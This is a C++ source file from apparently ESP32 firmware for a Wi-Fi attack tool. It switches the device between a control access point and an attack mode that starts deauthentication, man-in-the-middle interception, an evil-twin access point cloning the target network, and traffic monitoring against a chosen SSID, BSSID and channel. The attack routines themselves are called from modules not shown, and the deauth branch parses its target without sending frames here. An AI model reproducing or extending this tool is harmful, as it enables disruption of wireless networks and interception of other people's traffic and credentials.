#include "mode_manager.h"
#include "config.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include "webserver.h"
#include "deauth.h"
#include "mitm.h"
#include "eviltwin.h"

static SystemMode currentMode = MODE_AP;
static AttackConfig attackConfig;
static unsigned long attackStartTime = 0;
static bool autoSwitchBack = false;

void mode_init() {
  currentMode = MODE_AP;
  attackConfig.deauthEnabled = false;
  attackConfig.mitmEnabled = false;
  attackConfig.monitoringEnabled = false;
  attackConfig.attackDuration = 0;
}

void mode_switchTo(SystemMode newMode) {
  if (currentMode == newMode) return;
  
  Serial.printf("\n=== MODE SWITCH: %s -> %s ===\n", 
    currentMode == MODE_AP ? "AP" : "ATTACK",
    newMode == MODE_AP ? "AP" : "ATTACK");
  
  if (newMode == MODE_ATTACK) {
    // Switch to Attack Mode
    Serial.println("Stopping web server and AP...");
    
    // Stop web interface
    // server.end(); // AsyncWebServer doesn't have end(), just stop responding
    
    // Stop AP
    WiFi.softAPdisconnect(true);
    delay(500);
    
    // Switch to STA mode for attacks
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(500);
    
    Serial.println("Attack mode activated");
    
    // Start configured attacks
    if (attackConfig.deauthEnabled) {
      uint8_t bssid[6];
      sscanf(attackConfig.targetBSSID.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]);
      uint8_t client[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
      
      // In attack mode, we can actually do deauth
      Serial.println("Starting deauth attack...");
      esp_wifi_set_promiscuous(true);
      esp_wifi_set_channel(attackConfig.targetChannel, WIFI_SECOND_CHAN_NONE);
    }
    
    if (attackConfig.mitmEnabled) {
      mitm_startAttack(attackConfig.targetSSID, attackConfig.targetBSSID, attackConfig.targetChannel);
      // Setup evil twin
      eviltwin_startAP(attackConfig.targetSSID, "", attackConfig.targetChannel, false);
    }
    
    if (attackConfig.monitoringEnabled) {
      mitm_startMonitoring();
    }
    
    attackStartTime = millis();
    autoSwitchBack = (attackConfig.attackDuration > 0);
    currentMode = MODE_ATTACK;
    
  } else {
    // Switch back to AP Mode
    Serial.println("Stopping attacks...");
    
    if (attackConfig.deauthEnabled) {
      esp_wifi_set_promiscuous(false);
    }
    
    if (attackConfig.mitmEnabled) {
      mitm_stopAttack();
      eviltwin_stopAP();
    }
    
    if (attackConfig.monitoringEnabled) {
      mitm_stopMonitoring();
    }
    
    // Restart AP and web server
    WiFi.mode(WIFI_AP);
    delay(500);
    
    WiFi.softAP(DEFAULT_SSID, DEFAULT_PASS);
    delay(500);
    
    Serial.println("AP mode restored");
    Serial.printf("SSID: %s\n", DEFAULT_SSID);
    Serial.printf("IP: %s\n", WiFi.softAPIP().toString().c_str());
    
    currentMode = MODE_AP;
  }
}

SystemMode mode_getCurrent() {
  return currentMode;
}

SystemMode mode_getCurrentMode() {
  return currentMode;
}

bool mode_isAttackMode() {
  return currentMode == MODE_ATTACK;
}

void mode_loop() {
  // Auto-switch back to AP mode after attack duration
  if (autoSwitchBack && currentMode == MODE_ATTACK) {
    unsigned long elapsed = (millis() - attackStartTime) / 1000;
    if (elapsed >= attackConfig.attackDuration) {
      Serial.printf("\nAttack duration reached (%d seconds)\n", attackConfig.attackDuration);
      mode_switchTo(MODE_AP);
      autoSwitchBack = false;
    }
  }
}

void mode_setAttackConfig(const AttackConfig& config) {
  attackConfig = config;
  Serial.println("=== Attack Configuration ===");
  Serial.printf("Deauth: %s\n", config.deauthEnabled ? "YES" : "NO");
  Serial.printf("MITM: %s\n", config.mitmEnabled ? "YES" : "NO");
  Serial.printf("Monitoring: %s\n", config.monitoringEnabled ? "YES" : "NO");
  Serial.printf("Target: %s (%s) CH%d\n", 
    config.targetSSID.c_str(), config.targetBSSID.c_str(), config.targetChannel);
  Serial.printf("Duration: %d seconds\n", config.attackDuration);
}

AttackConfig mode_getAttackConfig() {
  return attackConfig;
}
